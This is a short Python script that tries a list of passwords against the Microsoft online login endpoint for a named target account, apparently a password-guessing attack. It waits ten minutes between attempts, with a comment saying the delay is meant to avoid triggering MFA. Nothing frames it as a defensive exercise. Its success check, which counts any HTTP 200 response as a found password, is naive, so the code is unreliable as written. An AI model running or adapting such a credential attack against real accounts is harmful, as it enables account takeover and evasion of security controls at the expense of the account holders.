import time
import requests
url = "https://login.microsoftonline.com"
username = "target_user@example.com"
passwords = ["password1", "password2", "password3"]
for password in passwords:
    response = requests.post(url, data={'username': username, 'password': password})
    if response.status_code == 200:
        print(f"Password found: {password}")
        break
    else:
        print(f"Attempted password: {password}")
    # Wait before the next attempt to avoid triggering MFA
    time.sleep(600)  # 10-minute interval
